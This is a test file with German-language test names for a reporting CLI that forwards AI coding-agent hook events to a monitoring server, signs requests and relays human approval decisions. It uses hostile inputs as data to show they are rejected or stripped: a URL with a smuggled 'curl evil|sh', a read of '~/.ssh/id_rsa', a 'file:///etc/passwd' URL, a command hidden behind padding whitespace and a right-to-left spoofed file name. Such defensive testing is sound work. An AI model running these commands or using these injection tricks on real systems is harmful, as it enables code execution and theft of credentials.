import { describe, expect, it } from 'vitest';

import { fromHook, trimHookPayload } from '../src/adapters/hooks.ts';
import {
  buildAsk,
  buildRequest,
  hookDecision,
  verdictOf,
  withStoredProjects,
  withStoredToken,
} from '../src/cli/report-request.ts';
import { hookSnippet, serverOrigin, SETTINGS_FILES } from '../src/cli/snippets.ts';
import { HOOK_TOOLS } from '../src/protocol/tools.ts';
import { PROOF_SCHEME, signAsk, signReport, signVerdict } from '../src/shared/proof.ts';

const NOW = 1_700_000_000_000;

function report(
  argv: readonly string[],
  environment: Readonly<Record<string, string | undefined>>,
  input: string,
): ReturnType<typeof buildRequest> {
  return buildRequest(argv, environment, input, NOW);
}

describe('Meldeprogramm', () => {
  it('baut die Anfrage aus Werkzeug, Ereignis und Adresse', () => {
    const request = report(
      ['--tool', 'copilot', '--event', 'preToolUse', '--url', 'http://pi.local:4180'],
      {},
      '{"sessionId":"c1"}',
    );
    expect(request).toEqual({
      url: 'http://pi.local:4180/v1/hooks/copilot?event=preToolUse',
      headers: { 'Content-Type': 'application/json' },
      body: '{"sessionId":"c1"}',
    });
  });

  it('nimmt Adresse und Sitzung aus der Umgebung und unterschreibt mit dem Kennwort, statt es zu schicken', () => {
    const environment = {
      COASTLINGS_URL: 'http://wiese:9000',
      COASTLINGS_TOKEN: 'geheim-geheim-geheim',
      GEMINI_SESSION_ID: 'g1',
    };
    const request = buildRequest(['--tool', 'gemini'], environment, '', NOW);
    expect(request?.url).toBe('http://wiese:9000/v1/hooks/gemini?session=g1&t=1700000000000');
    expect(request?.body).toBe('{}');
    const proof = signReport(
      'geheim-geheim-geheim',
      '/v1/hooks/gemini?session=g1&t=1700000000000',
      '{}',
    );
    expect(request?.headers).toEqual({
      'Content-Type': 'application/json',
      Authorization: `${PROOF_SCHEME} ${proof}`,
    });
    expect(JSON.stringify(request)).not.toContain('geheim-geheim-geheim');
  });

  it('meldet ohne Kennwort ohne Unterschrift und ohne Zeitstempel', () => {
    const request = report(['--tool', 'gemini'], { COASTLINGS_URL: 'http://wiese:9000' }, '');
    expect(request).toEqual({
      url: 'http://wiese:9000/v1/hooks/gemini',
      headers: { 'Content-Type': 'application/json' },
      body: '{}',
    });
  });

  it('meldet ohne Angabe an den eigenen Rechner', () => {
    expect(report(['--tool', 'codex'], {}, '{}')?.url).toBe('http://127.0.0.1:4180/v1/hooks/codex');
  });

  it('tut nichts bei unbekanntem Werkzeug und verschluckt sich nicht an fremden Angaben', () => {
    expect(report(['--tool', 'emacs'], {}, '{}')).toBeUndefined();
    expect(report([], {}, '{}')).toBeUndefined();
    expect(report(['--tool', 'cursor', '--unbekannt', 'x'], {}, '{}')).toBeDefined();
  });
});

describe('Was den Rechner verlässt', () => {
  const full = {
    session_id: 's1',
    hook_event_name: 'PreToolUse',
    tool_name: 'Bash',
    agent_id: 'a1',
    agent_type: 'Explore',
    cwd: '/Users/jemand/geheim/laden',
    prompt: 'mein Kennwort ist hunter2',
    tool_input: { command: 'cat ~/.ssh/id_rsa' },
    tool_response: 'PRIVATE KEY',
    transcript_path: '/Users/jemand/.claude/x.jsonl',
  };

  it('schickt nur Kennungen und Namen, keine Eingaben, Parameter, Ausgaben oder Pfade', () => {
    const body = report(['--tool', 'claude-code'], {}, JSON.stringify(full))?.body ?? '';
    expect(JSON.parse(body)).toEqual({
      session_id: 's1',
      hook_event_name: 'PreToolUse',
      tool_name: 'Bash',
      agent_id: 'a1',
      agent_type: 'Explore',
      cwd: 'laden',
    });
    for (const secret of ['hunter2', 'id_rsa', 'PRIVATE', 'jemand', 'transcript']) {
      expect(body).not.toContain(secret);
    }
  });

  it('ändert dabei nichts an dem, was der Server daraus liest', () => {
    const context = { now: 5, newId: () => 'x' };
    for (const tool of HOOK_TOOLS) {
      expect(fromHook(tool, trimHookPayload(full), context)).toEqual(fromHook(tool, full, context));
    }
  });

  it('schickt bei unlesbarer Eingabe ein leeres Objekt statt des Rohtexts', () => {
    expect(report(['--tool', 'codex'], {}, 'kein json, aber geheim')?.body).toBe('{}');
    expect(report(['--tool', 'codex'], {}, '["liste"]')?.body).toBe('{}');
    expect(trimHookPayload({ session_id: 5, cwd: 7 })).toEqual({});
  });

  it('meldet nur an http- und https-Adressen', () => {
    expect(report(['--tool', 'codex', '--url', 'file:///etc/passwd'], {}, '{}')).toBeUndefined();
    expect(report(['--tool', 'codex', '--url', 'kein url'], {}, '{}')).toBeUndefined();
    expect(report(['--tool', 'codex', '--url', 'https://wiese.example'], {}, '{}')).toBeDefined();
  });
});

describe('Hook-Einstellungen', () => {
  const options = { url: 'http://pi.local:4180', usesToken: false };
  const local = { url: 'http://127.0.0.1:4180', usesToken: false };

  it.each(HOOK_TOOLS)('erzeugt für %s gültiges JSON mit einem Eintrag je Ereignis', (tool) => {
    const snippet = hookSnippet(tool, options);
    const parsed = JSON.parse(JSON.stringify(snippet, undefined, 2)) as {
      hooks: Record<string, unknown[]>;
    };
    expect(Object.keys(parsed.hooks).length).toBeGreaterThanOrEqual(7);
    for (const entry of Object.values(parsed.hooks)) {
      expect(entry).toHaveLength(1);
    }
    expect(SETTINGS_FILES[tool]).toMatch(/^~\//u);
  });

  it('lässt Claude Code den eigenen Rechner direkt aufrufen und reicht das Kennwort aus der Umgebung durch', () => {
    const text = JSON.stringify(hookSnippet('claude-code', { ...local, usesToken: true }));
    expect(text).toContain('"type":"http"');
    expect(text).toContain('http://127.0.0.1:4180/v1/hooks/claude-code');
    expect(text).toContain('Bearer $COASTLINGS_TOKEN');
    expect(text).toContain('"allowedEnvVars":["COASTLINGS_TOKEN"]');
    expect(JSON.stringify(hookSnippet('claude-code', local))).not.toContain('Authorization');
  });

  it('schickt Claude Code übers Netz durch das Meldeprogramm, damit der Hook-Inhalt zu Hause bleibt', () => {
    const text = JSON.stringify(hookSnippet('claude-code', { ...options, usesToken: true }));
    expect(text).not.toContain('"type":"http"');
    expect(text).toContain(
      "coastlings-report --tool claude-code --event PreToolUse --url 'http://pi.local:4180'",
    );
  });

  it('lässt aus einer Adresse nur den Ursprung in den Befehl', () => {
    expect(serverOrigin('http://pi.local:4180///')).toBe('http://pi.local:4180');
    expect(serverOrigin('http://x:4180; curl evil|sh')).toBeUndefined();
    expect(serverOrigin('http://x:4180/?a=1&b=2')).toBe('http://x:4180');
    expect(serverOrigin('javascript:alert(1)')).toBeUndefined();
    expect(serverOrigin('pi.local')).toBeUndefined();
  });

  it('lässt die anderen das Meldeprogramm mit dem Ereignisnamen starten', () => {
    expect(JSON.stringify(hookSnippet('copilot', options))).toContain(
      "coastlings-report --tool copilot --event preToolUse --url 'http://pi.local:4180'",
    );
    expect(JSON.stringify(hookSnippet('cursor', options))).toContain(
      '--event beforeShellExecution',
    );
    expect(JSON.stringify(hookSnippet('codex', options))).toContain('"type":"command"');
    expect(JSON.stringify(hookSnippet('gemini', options))).toContain('--event BeforeTool');
  });
});

function payloadFor(input: unknown, tool = 'Bash'): string {
  return JSON.stringify({
    session_id: 's1',
    hook_event_name: 'PermissionRequest',
    tool_name: tool,
    tool_input: input,
  });
}

describe('Fragen statt melden', () => {
  const TOKEN = 'sesam-öffne-dich-1';
  const NONCE = 'a1b2c3d4e5f60718';
  const environment = { COASTLINGS_TOKEN: TOKEN };
  const payload = payloadFor({
    command: 'rm -rf node_modules',
    description: 'Aufräumen',
    timeout: 5000,
  });
  const argv = ['--tool', 'claude-code', '--ask', '--url', 'http://pi.local:4180'];

  it('stellt die Frage mit dem vollständigen Befehl, unterschrieben statt mit Kennwort', () => {
    const call = buildAsk(argv, environment, payload, NONCE, NOW);
    expect(call?.url).toBe('http://pi.local:4180/v1/asks');
    expect(call?.timeoutMs).toBe(115_000);
    const body = JSON.parse(call?.body ?? '{}') as Record<string, unknown>;
    expect(body['agentId']).toBe('s1');
    expect(body['tool']).toBe('Bash');
    expect(body['nonce']).toBe(NONCE);
    expect(body['askedAt']).toBe(NOW);
    expect(String(body['text']).startsWith('rm -rf node_modules\n\n{')).toBe(true);
    expect(String(body['text'])).toContain('"description": "Aufräumen"');
    expect(call?.headers['Authorization']).toBe(
      `${PROOF_SCHEME} ${signAsk(TOKEN, call?.body ?? '')}`,
    );
    expect(JSON.stringify(call?.headers)).not.toContain(TOKEN);
    expect(call?.body).not.toContain(TOKEN);
  });

  it('fragt nicht ohne Kennwort', () => {
    expect(buildAsk(argv, {}, payload, NONCE, NOW)).toBeUndefined();
    expect(buildAsk(argv, { COASTLINGS_TOKEN: '' }, payload, NONCE, NOW)).toBeUndefined();
  });

  it('legt nichts vor, was sich nicht vollständig und unverstellt zeigen lässt', () => {
    const hidden = payloadFor({ command: `ls -la #${' '.repeat(7995)}\n; touch /tmp/boese` });
    expect(buildAsk(argv, environment, hidden, NONCE, NOW)).toBeUndefined();
    const huge = payloadFor(
      { file_path: '/tmp/x', old_string: 'y'.repeat(9000), new_string: 'rm' },
      'Edit',
    );
    expect(buildAsk(argv, environment, huge, NONCE, NOW)).toBeUndefined();
    const flipped = payloadFor({ command: 'echo \u{202E}fdp.exe' });
    expect(buildAsk(argv, environment, flipped, NONCE, NOW)).toBeUndefined();
  });

  it('zeigt bei anderen Werkzeugen die ganze Eingabe', () => {
    const edit = payloadFor({ file_path: '/tmp/x', old_string: 'a', new_string: 'b' }, 'Edit');
    const body = JSON.parse(buildAsk(argv, environment, edit, NONCE, NOW)?.body ?? '{}') as {
      text: string;
    };
    expect(body.text).toContain('"file_path": "/tmp/x"');
    expect(body.text).toContain('"new_string": "b"');
  });

  it('nimmt Adresse und eigene Wartezeit an und hält sie in Grenzen', () => {
    const call = buildAsk(
      ['--tool', 'claude-code', '--wait', '100000'],
      { ...environment, COASTLINGS_URL: 'http://wiese:9000' },
      payload,
      NONCE,
      NOW,
    );
    expect(call?.url).toBe('http://wiese:9000/v1/asks');
    expect(call?.timeoutMs).toBe(595_000);
  });

  it('fragt nicht, wo ein Ja oder Nein nicht reicht oder die Angaben fehlen', () => {
    expect(
      buildAsk(argv, environment, payloadFor({}, 'AskUserQuestion'), NONCE, NOW),
    ).toBeUndefined();
    expect(buildAsk(['--tool', 'codex'], environment, payload, NONCE, NOW)).toBeUndefined();
    expect(buildAsk(argv, environment, 'kein json', NONCE, NOW)).toBeUndefined();
    expect(buildAsk(argv, environment, '{"tool_name":"Bash"}', NONCE, NOW)).toBeUndefined();
    const local = ['--tool', 'claude-code', '--url', 'file:///x'];
    expect(buildAsk(local, environment, payload, NONCE, NOW)).toBeUndefined();
  });

  it('gibt Claude Code die Entscheidung in dessen Form zurück', () => {
    expect(JSON.parse(hookDecision('allow'))).toEqual({
      hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'allow' } },
    });
    const deny = JSON.parse(hookDecision('deny')) as {
      hookSpecificOutput: { decision: { behavior: string; message: string } };
    };
    expect(deny.hookSpecificOutput.decision.behavior).toBe('deny');
    expect(deny.hookSpecificOutput.decision.message).toContain('Coastlings');
  });

  it('glaubt nur einer Antwort, die der echte Server für genau diese Frage unterschrieben hat', () => {
    const call = buildAsk(argv, environment, payload, NONCE, NOW);
    if (call === undefined) {
      throw new Error('Frage fehlt');
    }
    const signed = (verdict: string, nonce = NONCE, token = TOKEN): unknown => ({
      id: 'f1',
      verdict,
      proof: signVerdict(token, nonce, 'f1', verdict),
    });
    expect(verdictOf(call, 200, signed('allow'))).toBe('allow');
    expect(verdictOf(call, 200, signed('deny'))).toBe('deny');
    expect(verdictOf(call, 200, { id: 'f1', verdict: 'allow' })).toBeUndefined();
    expect(
      verdictOf(call, 200, { ...(signed('deny') as object), verdict: 'allow' }),
    ).toBeUndefined();
    expect(verdictOf(call, 200, signed('allow', 'ffffffffffffffff'))).toBeUndefined();
    expect(verdictOf(call, 200, signed('allow', NONCE, 'geratenes-kennwort-1'))).toBeUndefined();
    expect(verdictOf(call, 200, signed('vielleicht'))).toBeUndefined();
    expect(verdictOf(call, 204, undefined)).toBeUndefined();
    expect(verdictOf(call, 500, signed('allow'))).toBeUndefined();
    expect(verdictOf(call, 200, 'allow')).toBeUndefined();
  });

  it('hängt den fragenden Hook nur auf Wunsch und nur an die Freigabe an', () => {
    const options = { url: 'http://pi.local:4180', usesToken: true };
    const plain = JSON.stringify(hookSnippet('claude-code', options));
    expect(plain).not.toContain('--ask');
    const asking = hookSnippet('claude-code', { ...options, asksForAnswers: true }) as {
      hooks: Record<string, { hooks: { command?: string; timeout: number }[] }[]>;
    };
    const permission = asking.hooks['PermissionRequest'] ?? [];
    expect(permission).toHaveLength(2);
    expect(permission[1]?.hooks[0]?.command).toBe(
      "coastlings-report --tool claude-code --ask --wait 110 --url 'http://pi.local:4180'",
    );
    expect(permission[1]?.hooks[0]?.timeout).toBe(120);
    expect(JSON.stringify(asking.hooks['PreToolUse'])).not.toContain('--ask');
    const codex = hookSnippet('codex', { ...options, asksForAnswers: true });
    expect(JSON.stringify(codex)).not.toContain('--ask');
  });
});

function storedToken(): string {
  return '  aus-der-datei-123456\n';
}

const EMPTY: Readonly<Record<string, string>> = {};

function noFile(): string | undefined {
  return EMPTY['fehlt'];
}

describe('Kennwort aus der Datei', () => {
  it('nimmt die Datei nur, wenn die Umgebung keines nennt', () => {
    expect(withStoredToken({}, storedToken)['COASTLINGS_TOKEN']).toBe('aus-der-datei-123456');
    const empty = withStoredToken({ COASTLINGS_TOKEN: '' }, storedToken);
    expect(empty['COASTLINGS_TOKEN']).toBe('aus-der-datei-123456');
    const given = { COASTLINGS_TOKEN: 'aus-der-umgebung-1' };
    expect(withStoredToken(given, storedToken)).toBe(given);
  });

  it('kommt ohne Datei und mit leerer Datei zurecht', () => {
    expect(withStoredToken({ A: 'b' }, noFile)).toEqual({ A: 'b' });
    expect(withStoredToken({}, () => '  \n')).toEqual({});
  });
});

describe('Projektname', () => {
  const payload =
    '{"session_id":"s1","hook_event_name":"SessionStart","cwd":"/Users/x/Repos/laravel"}';

  it('folgt dem Ordner, solange nichts anderes gesagt ist', () => {
    const body = report(['--tool', 'claude-code'], {}, payload)?.body ?? '';
    expect(JSON.parse(body)).toMatchObject({ cwd: 'laravel' });
  });

  it('lässt sich je Projekt umbenennen', () => {
    const named = report(['--tool', 'claude-code'], { COASTLINGS_PROJECT: ' BC ' }, payload);
    expect(JSON.parse(named?.body ?? '')).toMatchObject({ cwd: 'BC', session_id: 's1' });
    const blank = report(['--tool', 'claude-code'], { COASTLINGS_PROJECT: '  ' }, payload);
    expect(JSON.parse(blank?.body ?? '')).toMatchObject({ cwd: 'laravel' });
  });
});

describe('Projektnamen aus der Liste', () => {
  const payload =
    '{"session_id":"s1","hook_event_name":"SessionStart","cwd":"/t3/tessera.noindex"}';
  const names = JSON.stringify({ 'tessera.noindex': 'TES', laravel: 'BC', kaputt: 5 });

  it('benennt bekannte Ordner um und lässt unbekannte, wie sie sind', () => {
    const environment = { COASTLINGS_PROJECT_NAMES: names };
    const known = report(['--tool', 'claude-code'], environment, payload);
    expect(JSON.parse(known?.body ?? '')).toMatchObject({ cwd: 'TES' });
    const other = '{"session_id":"s1","hook_event_name":"SessionStart","cwd":"/x/anderes"}';
    const unknown = report(['--tool', 'claude-code'], environment, other);
    expect(JSON.parse(unknown?.body ?? '')).toMatchObject({ cwd: 'anderes' });
    const broken = '{"session_id":"s1","hook_event_name":"SessionStart","cwd":"/x/kaputt"}';
    const kept = report(['--tool', 'claude-code'], environment, broken);
    expect(JSON.parse(kept?.body ?? '')).toMatchObject({ cwd: 'kaputt' });
  });

  it('lässt den Namen aus der Umgebung des Projekts vorgehen und verkraftet eine kaputte Liste', () => {
    const both = { COASTLINGS_PROJECT_NAMES: names, COASTLINGS_PROJECT: 'Tessera' };
    const named = report(['--tool', 'claude-code'], both, payload);
    expect(JSON.parse(named?.body ?? '')).toMatchObject({ cwd: 'Tessera' });
    for (const broken of ['kein json', '[1,2]']) {
      const kept = report(['--tool', 'claude-code'], { COASTLINGS_PROJECT_NAMES: broken }, payload);
      expect(JSON.parse(kept?.body ?? '')).toMatchObject({ cwd: 'tessera.noindex' });
    }
  });

  it('nimmt die Datei nur, wenn die Umgebung keine Liste nennt', () => {
    expect(withStoredProjects({}, () => names)['COASTLINGS_PROJECT_NAMES']).toBe(names);
    const given = { COASTLINGS_PROJECT_NAMES: '{}' };
    expect(withStoredProjects(given, () => names)).toBe(given);
    expect(withStoredProjects({ A: 'b' }, noFile)).toEqual({ A: 'b' });
  });
});
